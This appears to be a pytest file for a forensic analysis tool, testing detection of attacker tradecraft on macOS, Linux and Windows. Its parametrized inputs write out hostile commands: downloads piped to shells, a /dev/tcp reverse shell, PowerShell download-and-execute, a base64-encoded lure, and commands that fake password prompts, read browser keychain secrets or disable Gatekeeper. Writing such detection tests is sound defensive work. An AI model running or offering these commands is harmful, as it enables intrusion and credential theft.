"""Generic attacker tradecraft: command lines, staged credential stores, hidden programs,
disguised launchd jobs, shell history decoding and local log times.

Every command, path, domain and label here is synthetic (example.com/.test domains, invented
users and IDs); none comes from a real system.
"""
from __future__ import annotations

import base64
import os
from pathlib import Path

import pytest

from app.analysis.command_line import assess_command, decode_inline_payloads
from app.analysis.staging import hidden_program, in_staging_location, staged_credential_store, staged_extension_id
from app.ingest.artifact_normalizers import normalize_linux_row
from app.ingest.browser.normalizer import _derive_browser_name, _normalize_windows_path
from app.ingest.identity_extraction import extract_user_from_path
from app.ingest.linux.local_time import host_clock_for
from app.ingest.linux.shell_history import parse_shell_history, unmetafy_zsh
from app.ingest.macos.launchd import suspicious_indicators
from app.ingest.normalizer import _apply_suspicious_tags, base_document
from app.ingest.uac.bodyfile_hunt import parse_bodyfile_hunt
from app.workers import tasks

LURE_INNER = 'export X=1;curl -fsSL "https://payload.example.test/c/abc/mac.sh"| zsh'
LURE = f"echo '{base64.b64encode(LURE_INNER.encode()).decode()}' | base64 -D | zsh"


# -- command lines ----------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("command", "key"),
    [
        ("curl -sSL https://bad.example.test/x.sh | sudo bash", "download_piped_to_interpreter"),
        ('bash -c "$(wget -qO- http://bad.example.test/i)"', "interpreter_runs_download"),
        ("bash -i >& /dev/tcp/192.0.2.10/4444 0>&1", "reverse_shell"),
        ("mshta https://bad.example.test/a.hta", "mshta_remote"),
        ('powershell -w h -c "iwr http://192.0.2.5/a.ps1 | iex"', "powershell_download_exec"),
        ("osascript -e 'display dialog \"Helper\" default answer \"\" with hidden answer'", "fake_password_prompt"),
        ("dscl . authonly someone secret", "password_validation_dscl"),
        ("security find-generic-password -wa 'Chrome Safe Storage'", "browser_safe_storage"),
        ("spctl --master-disable", "gatekeeper_disabled"),
        ("xattr -d com.apple.quarantine /Applications/Tool.app", "quarantine_removed"),
        ("unset HISTFILE", "history_tampering"),
        ("/tmp/.hiddenbin --daemon", "hidden_program_in_temp"),
        ("cmd /c start powershell # I am not a robot - reCAPTCHA Verification ID: 1234", "clickfix_lure_comment"),
    ],
)
def test_tradecraft_is_named(command: str, key: str) -> None:
    assessment = assess_command(command)
    assert key in {match.key for match in assessment.matches}


@pytest.mark.parametrize(
    "command",
    [
        "ls -la", "git push origin main", "curl -o file.zip https://example.com/f.zip", "base64 -D in.txt > out",
        "echo $PATH | base64", "cat /tmp/.lockfile", "ls /tmp/.X11-unix", "sudo launchctl list",
        "docker run --rm -it ubuntu bash", "grep -r 'curl|sh' notes.txt", "python3 -m pytest", "npm install",
    ],
)
def test_everyday_commands_are_not_flagged(command: str) -> None:
    assert not assess_command(command)


def test_encoded_lure_is_decoded_and_its_payload_classified() -> None:
    assessment = assess_command(LURE)
    assert assessment.severity == "high"
    assert LURE_INNER in assessment.decoded_commands
    assert any(match.key == "download_piped_to_interpreter" and match.decoded for match in assessment.matches)
    assert any("payload.example.test" in reason for reason in assessment.reasons)


def test_powershell_encoded_command_is_decoded() -> None:
    inner = "IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.7/a')"
    encoded = base64.b64encode(inner.encode("utf-16-le")).decode()
    assert inner in decode_inline_payloads(f"powershell -NoP -EncodedCommand {encoded}")
    assert assess_command(f"powershell -NoP -EncodedCommand {encoded}").severity == "high"


def test_official_installers_are_low() -> None:
    assessment = assess_command('/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"')
    assert assessment.severity == "low"


# -- shell history ----------------------------------------------------------------------------------


def test_multiline_zsh_commands_are_joined_with_their_time() -> None:
    content = (
        ": 1700000000:0;for f in a b; do\\\n"
        "  echo $f\\\n"
        "done\n"
        ": 1700000060:0;ls\n"
    )
    rows = parse_shell_history(content, source_path="[root]/Users/someone/.zsh_history")
    assert [row["command"].splitlines()[0] for row in rows] == ["for f in a b; do\\", "ls"]
    assert rows[0]["timestamp"].startswith("2023-11-14T22:13:20")
    assert rows[0]["username"] == "someone"


def test_zsh_metafied_characters_are_decoded() -> None:
    text = "echo está".encode("utf-8")
    metafied = bytearray()
    for byte in text:
        if byte >= 0x83 and byte <= 0xA2:
            metafied += bytes([0x83, byte ^ 0x20])
        else:
            metafied.append(byte)
    assert unmetafy_zsh(bytes(metafied)) == text
    rows = parse_shell_history(b": 1700000000:0;" + bytes(metafied) + b"\n", source_path="home/x/.zsh_history")
    assert rows[0]["command"] == "echo está"


def test_shell_history_lure_becomes_a_named_detection() -> None:
    row = parse_shell_history(f": 1700000000:0;{LURE}\n", source_path="[root]/Users/someone/.zsh_history")[0]
    base = base_document("case-1", "ev-1", "art-1", row, {"artifact_type": "linux_shell_history"})
    doc = _apply_suspicious_tags(normalize_linux_row(base, row, source_path=row["source_file"], artifact_type="linux_shell_history"))
    assert doc["event"]["severity"] in {"high", "critical"}
    assert {"suspicious_command", "command_tradecraft", "encoded_command"} <= set(doc["tags"])
    detection = tasks._builtin_detection_from_document(doc)
    assert detection is not None and detection[0] == "encoded_payload_executed"


# -- staging ----------------------------------------------------------------------------------------


def test_staged_credential_stores() -> None:
    assert staged_credential_store("/private/var/folders/ab/xyz/T/hs-1/fetch/chrome/Default/Login Data") == "Login Data"
    assert staged_credential_store("C:\\Users\\a\\AppData\\Local\\Temp\\x\\Network\\Cookies") == "Cookies"
    assert staged_credential_store("/tmp/.s/key4.db") == "key4.db"
    # The browser's own profile, another evidence tree on a workstation, a folder merely named tmp.
    assert staged_credential_store("/Users/a/Library/Application Support/Google/Chrome/Default/Login Data") is None
    assert staged_credential_store("/Users/a/cases/tmp/x/[root]/Users/b/Library/Application Support/Google/Chrome/Default/Login Data") is None
    assert staged_credential_store("/Users/a/project/data/tmp/Login Data") is None
    assert staged_credential_store("/home/a/.config/google-chrome/Default/Cookies") is None
    assert in_staging_location("/home/a/.hidden-stash/Cookies")


def test_staged_extension_and_hidden_programs() -> None:
    assert staged_extension_id("/private/var/folders/ab/T/hs-1/ext/brave_Default/abcdefghijklmnopabcdefghijklmnop/les/LOG") == "abcdefghijklmnopabcdefghijklmnop"
    assert hidden_program("/private/tmp/.loader", size=5_000_000, executable=False)
    assert hidden_program("/Users/a/Library/Application Support/.com.apple.fake/Helper", size=700_000, executable=True)
    assert hidden_program("/Users/a/Library/Containers/c/Data/Library/Application Support/.tipkit/store.db-wal", size=900_000, executable=False) is None
    assert hidden_program("/tmp/.lock", size=4, executable=False) is None


def _bodyfile_line(path: str, mode: str, size: int, birth: int) -> str:
    return f"0|{path}|1|{mode}|501|20|{size}|{birth}|{birth}|{birth}|{birth}\n"


def test_bodyfile_hunt_reports_only_the_leads(tmp_path: Path) -> None:
    body = tmp_path / "bodyfile.txt"
    body.write_text(
        _bodyfile_line("/private/tmp/.loader", "-rwxr-xr-x", 4_000_000, 1700000000)
        + _bodyfile_line("/private/var/folders/ab/T/hs-1/fetch/chrome/Default/Login Data", "-rw-r--r--", 40960, 1700000050)
        + _bodyfile_line("/private/var/folders/ab/T/hs-1/ext/brave_Default/abcdefghijklmnopabcdefghijklmnop/les/LOG", "-rw-r--r--", 10, 1700000060)
        + _bodyfile_line("/private/var/folders/ab/T/hs-1/ext/brave_Default/abcdefghijklmnopabcdefghijklmnop/les/CURRENT", "-rw-r--r--", 10, 1700000060)
        + _bodyfile_line("/Users/a/Library/Application Support/Google/Chrome/Default/Login Data", "-rw-r--r--", 40960, 1690000000)
        + _bodyfile_line("/Users/a/Documents/report.pdf", "-rw-r--r--", 1000, 1690000000),
        encoding="utf-8",
    )
    rows = parse_bodyfile_hunt(body, "bodyfile/bodyfile.txt")
    assert sorted(row["event_action"] for row in rows) == ["credential_store_staged", "extension_data_staged", "hidden_program"]
    assert all(row["timestamp"] for row in rows)


# -- launchd, browser, identity ---------------------------------------------------------------------


def test_launchd_job_disguised_as_apple() -> None:
    indicators = suspicious_indicators("/bin/bash", ["/bin/bash", "/Users/a/Library/Application Support/.com.apple.fake/.svc"], label="com.apple.fake.helper")
    assert {"apple_label_impersonation", "script_in_hidden_directory"} <= set(indicators)
    assert suspicious_indicators("/usr/libexec/real", ["/usr/libexec/real"], label="com.apple.real") == []
    assert suspicious_indicators("/Library/PrivilegedHelperTools/com.vendor.helper", [], label="com.vendor.helper") == []


def test_browser_names_and_posix_paths() -> None:
    assert _derive_browser_name("Safari", "[root]/Users/a/Library/Safari/History.db", None, None) == "Safari"
    assert _normalize_windows_path("/Users/a/Downloads/x.pdf") == "/Users/a/Downloads/x.pdf"
    assert _normalize_windows_path("C:/Users/a/Downloads/x.exe") == "C:\\Users\\a\\Downloads\\x.exe"
    assert extract_user_from_path("/Users/someone/Downloads/x.pdf") == "someone"
    assert extract_user_from_path("[root]/home/other/.bash_history") == "other"
    assert extract_user_from_path("/Users/Shared/x") is None


# -- local times ------------------------------------------------------------------------------------


def test_macos_localtime_link_gives_the_zone(tmp_path: Path) -> None:
    root = tmp_path / "collection" / "[root]"
    (root / "private" / "etc").mkdir(parents=True)
    (root / "private" / "var" / "log").mkdir(parents=True)
    os.symlink("/var/db/timezone/zoneinfo/Europe/Madrid", root / "private" / "etc" / "localtime")
    log = root / "private" / "var" / "log" / "x.log"
    log.write_text("x", encoding="utf-8")
    assert host_clock_for(log).zone_name == "Europe/Madrid"


def test_program_run_from_a_hiding_place() -> None:
    from app.analysis.staging import executed_from_hidden_location

    assert executed_from_hidden_location("/private/tmp/.loader")
    assert executed_from_hidden_location("/Users/a/Library/Application Support/.com.apple.fake/Helper")
    assert executed_from_hidden_location("/usr/libexec/airportd") is None
    assert executed_from_hidden_location("/tmp/build/tool") is None
